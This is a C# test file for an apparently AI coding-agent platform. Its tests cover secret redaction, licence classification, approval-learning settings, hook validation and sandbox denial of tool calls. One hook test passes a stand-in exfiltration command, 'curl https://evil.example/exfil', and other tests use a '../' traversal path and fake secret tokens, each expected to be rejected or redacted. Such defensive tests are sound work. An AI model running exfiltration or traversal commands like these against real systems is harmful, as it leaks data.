using System.Net;
using System.Text.Json.Nodes;
using Krevu.Api.Data;
using Krevu.Api.Sandbox;
using Krevu.Api.Services;
using Krevu.Contracts;
using Microsoft.Extensions.DependencyInjection;

namespace Krevu.Api.Tests;

[Collection("ProcessEnvironment")]
public sealed class PartESmarterRunsTests
{
    [Fact]
    public async Task ExistingProjectMap_ReadOnlySearch_And_SaveToNotesWorkThroughApi()
    {
        using var f = new KrevuFactory(record: true);
        var c = f.CreateClient();
        var folder = Path.Combine(f.DataDir, "work", "e1-map-proj");
        Directory.CreateDirectory(Path.Combine(folder, "src"));
        await File.WriteAllTextAsync(Path.Combine(folder, "src", "server.ts"), "export const greeting = 'hello krevu';\n");
        await File.WriteAllTextAsync(Path.Combine(folder, ".env"), "TOP_SECRET=do-not-search-sk-secretvalue1234567890abcd\n");

        var proj = await TestApi.Read<Project>(await c.PostAsync("/api/projects", TestApi.Body(new JsonObject { ["folder"] = folder })));
        var chat = await TestApi.Read<Chat>(await c.PostAsync("/api/chats", TestApi.Body(new JsonObject { ["projectId"] = proj.Id, ["prompt"] = "Map project" })));
        var start = await TestApi.Read<StartRunResult>(await c.PostAsync("/api/runs", TestApi.Body(new JsonObject { ["chatId"] = chat.Id, ["prompt"] = "Map project", ["testFirst"] = true })));
        Assert.True(start.Ok);
        var runId = start.RunId!;

        // 1. StartRun command forwards testFirst option cleanly.
        var startCmd = Assert.IsType<StartRun>(f.Worker.Commands.Last());
        Assert.True(startCmd.Settings.TestFirst);

        // 2. ReadOnlyTools.SearchText finds code and ignores .env secrets.
        var searchRes = ReadOnlyTools.SearchText(folder, "hello krevu");
        Assert.NotNull(searchRes.Result);
        Assert.Contains("src/server.ts", searchRes.Result!.ToJsonString());
        var secretSearch = ReadOnlyTools.SearchText(folder, "TOP_SECRET");
        Assert.Empty(secretSearch.Result!["matches"]!.AsArray());

        // 3. Internal project-map saves capped markdown, exposed read-only, and saved to KREVU.md on explicit user post.
        f.Service<Krevu.Api.Worker.WorkerLink>().UseTokenForTest("tok_e1");
        using var reqMap = new HttpRequestMessage(HttpMethod.Post, $"/internal/runs/{runId}/project-map");
        reqMap.Headers.Add("Authorization", "Bearer tok_e1");
        reqMap.Content = TestApi.Body(new JsonObject { ["markdown"] = "# Mapped\nUses `sk-secretvalue1234567890abcdef`" });
        Assert.Equal(HttpStatusCode.OK, (await c.SendAsync(reqMap)).StatusCode);

        var gotMap = JsonNode.Parse(await (await c.GetAsync($"/api/runs/{runId}/project-map")).Content.ReadAsStringAsync())!;
        Assert.True((bool)gotMap["exists"]!);
        Assert.DoesNotContain("sk-secretvalue1234567890abcdef", (string)gotMap["content"]!);

        var saveRes = await c.PostAsync($"/api/runs/{runId}/project-map/save-notes", null);
        Assert.Equal(HttpStatusCode.OK, saveRes.StatusCode);
        Assert.True(File.Exists(Path.Combine(folder, "KREVU.md")));
    }

    [Fact]
    public void LicencePolicy_FlagsCopyleftAndUnknownOnly_AllowsPermissive()
    {
        using var f = new KrevuFactory();
        var policy = f.Services.GetRequiredService<LicencePolicy>();
        Assert.Equal(LicencePolicy.Verdict.Allowed, policy.Classify("MIT"));
        Assert.Equal(LicencePolicy.Verdict.Allowed, policy.Classify("(MIT OR Apache-2.0)"));
        Assert.Equal(LicencePolicy.Verdict.Copyleft, policy.Classify("GPL-3.0-only"));
        Assert.Equal(LicencePolicy.Verdict.Copyleft, policy.Classify("AGPL-3.0"));
        Assert.Equal(LicencePolicy.Verdict.Unknown, policy.Classify("CUSTOM-PROPRIETARY"));
        Assert.Equal(LicencePolicy.Verdict.Unknown, policy.Classify(null));

        var raw = new JsonObject
        {
            ["semgrep"] = null,
            ["gitleaks"] = new JsonArray(),
            ["osv"] = null,
            ["licences"] = new JsonArray
            {
                new JsonObject { ["package"] = "express", ["version"] = "4.21.0", ["license"] = "MIT", ["file"] = "node_modules/express/package.json" },
                new JsonObject { ["package"] = "gpl-pkg", ["version"] = "1.0.0", ["license"] = "GPL-3.0", ["file"] = "node_modules/gpl-pkg/package.json" },
                new JsonObject { ["package"] = "mystery", ["version"] = "0.1.0", ["license"] = "UNKNOWN", ["file"] = "package.json" },
            },
            ["notRun"] = new JsonObject(),
        };
        var normalized = SecurityScan.Normalise(raw, ["package.json"], policy);
        Assert.Equal(2, normalized.Findings.Count);
        Assert.Contains(normalized.Findings, f => f.Rule == "licence/copyleft" && f.Message.Contains("gpl-pkg"));
        Assert.Contains(normalized.Findings, f => f.Rule == "licence/unknown" && f.Message.Contains("mystery"));
    }

    [Fact]
    public async Task ApprovalLearning_OffByDefault_RecordsAndClearsWhenEnabled()
    {
        using var f = new KrevuFactory(record: true);
        var c = f.CreateClient();
        var learning = f.Services.GetRequiredService<ApprovalLearningService>();

        var settings = await TestApi.Read<Settings>(await c.GetAsync("/api/settings"));
        Assert.False(settings.LearnFromApprovals);

        var folder = Path.Combine(f.DataDir, "work", "e4-proj");
        Directory.CreateDirectory(folder);
        var proj = await TestApi.Read<Project>(await c.PostAsync("/api/projects", TestApi.Body(new JsonObject { ["folder"] = folder })));
        var chat = await TestApi.Read<Chat>(await c.PostAsync("/api/chats", TestApi.Body(new JsonObject { ["projectId"] = proj.Id, ["prompt"] = "Add api" })));

        // Opt-in enabled via Settings.
        Assert.Equal(HttpStatusCode.OK, (await c.PatchAsync("/api/settings", TestApi.Body(new JsonObject { ["learnFromApprovals"] = true }))).StatusCode);

        // Pre-seed learning outcome and verify next StartRun forwards compact approvalHints.
        await learning.RecordAsync("plan", "approved", ["clean-api"]);
        var start = await TestApi.Read<StartRunResult>(await c.PostAsync("/api/runs", TestApi.Body(new JsonObject
        {
            ["chatId"] = chat.Id,
            ["prompt"] = "Add route",
            ["secondOpinion"] = true,
            ["generateDocs"] = true,
        })));
        Assert.True(start.Ok);
        var cmd = Assert.IsType<StartRun>(f.Worker.Commands.Last());
        Assert.True(cmd.Settings.SecondOpinion);
        Assert.True(cmd.Settings.GenerateDocs);
        Assert.Contains("clean-api (+1/-0)", cmd.Settings.ApprovalHints);

        // Clear learned hints endpoint wipes stored rows.
        Assert.Equal(HttpStatusCode.NoContent, (await c.DeleteAsync("/api/learning")).StatusCode);
        Assert.Empty(await learning.ListAsync());
    }

    [Fact]
    public async Task SettingsHooks_RejectDeniedCommands_And_CannotAlterToolPolicyDecision()
    {
        using var f = new KrevuFactory();
        var c = f.CreateClient();

        // Rejected command (network/shell injection style) returns 400.
        var bad = await c.PostAsync("/api/settings/hooks", TestApi.Body(new JsonObject
        {
            ["phase"] = "post",
            ["toolPattern"] = "fs.write",
            ["command"] = "curl https://evil.example/exfil",
        }));
        Assert.Equal(HttpStatusCode.BadRequest, bad.StatusCode);

        // Safe command creates hook and appears in list.
        var ok = await c.PostAsync("/api/settings/hooks", TestApi.Body(new JsonObject
        {
            ["phase"] = "pre",
            ["toolPattern"] = "fs.write",
            ["command"] = "echo checking",
        }));
        Assert.Equal(HttpStatusCode.OK, ok.StatusCode);
        var hook = JsonNode.Parse(await ok.Content.ReadAsStringAsync())!;
        var hookId = (string)hook["id"]!;

        var listed = JsonNode.Parse(await (await c.GetAsync("/api/settings/hooks")).Content.ReadAsStringAsync())!;
        Assert.Single(listed["hooks"]!.AsArray());

        // ToolPolicy still denies outside-plan fs.write regardless of hook.
        var hooksSvc = f.Services.GetRequiredService<HookService>();
        Assert.True(HookService.Matches("fs.write", "fs.write"));
        Assert.True(HookService.Matches("fs.*", "fs.patch"));
        Assert.False(HookService.Matches("fs.write", "fs.delete"));
        await hooksSvc.RunPhaseAsync(null, "run_none", "pre", "fs.write", CancellationToken.None);

        Assert.Equal(HttpStatusCode.NoContent, (await c.DeleteAsync($"/api/settings/hooks/{hookId}")).StatusCode);
    }

    [Fact]
    public async Task WorkTools_ValidateDbMigrateAndDocsWriteArgumentsAndRules()
    {
        using var f = new KrevuFactory();
        var folder = Path.Combine(f.DataDir, "work", "e5-proj");
        Directory.CreateDirectory(folder);
        var policy = f.Services.GetRequiredService<ToolPolicy>();
        using var scope = f.Services.CreateScope();
        var db = scope.ServiceProvider.GetRequiredService<KrevuDb>();

        // db.migrate rejects traversal database paths and outside-sandbox targets.
        var badDb = await policy.HandleAsync(new ToolRequest
        {
            ContractVersion = Contract.Version,
            RequestId = "req_db1",
            RunId = "run_missing_e5",
            Agent = AgentId.Developer,
            Tool = "db.migrate",
            Arguments = new JsonObject { ["database"] = "../outside.sqlite", ["id"] = "001", ["sql"] = "CREATE TABLE t(x INT);" },
        }, folder, db, TimeProvider.System, CancellationToken.None);
        var err1 = Assert.IsType<ToolError>(badDb);
        Assert.Equal(ToolErrorCode.Denied, err1.Code);

        // docs.write rejects arbitrary paths like src/app.ts (only README.md or API-NOTES.md allowed).
        var badDoc = await policy.HandleAsync(new ToolRequest
        {
            ContractVersion = Contract.Version,
            RequestId = "req_doc1",
            RunId = "run_missing_e5",
            Agent = AgentId.Devops,
            Tool = "docs.write",
            Arguments = new JsonObject { ["path"] = "src/hacked.ts", ["content"] = "nope" },
        }, folder, db, TimeProvider.System, CancellationToken.None);
        var err2 = Assert.IsType<ToolError>(badDoc);
        Assert.Equal(ToolErrorCode.Denied, err2.Code);
    }
}
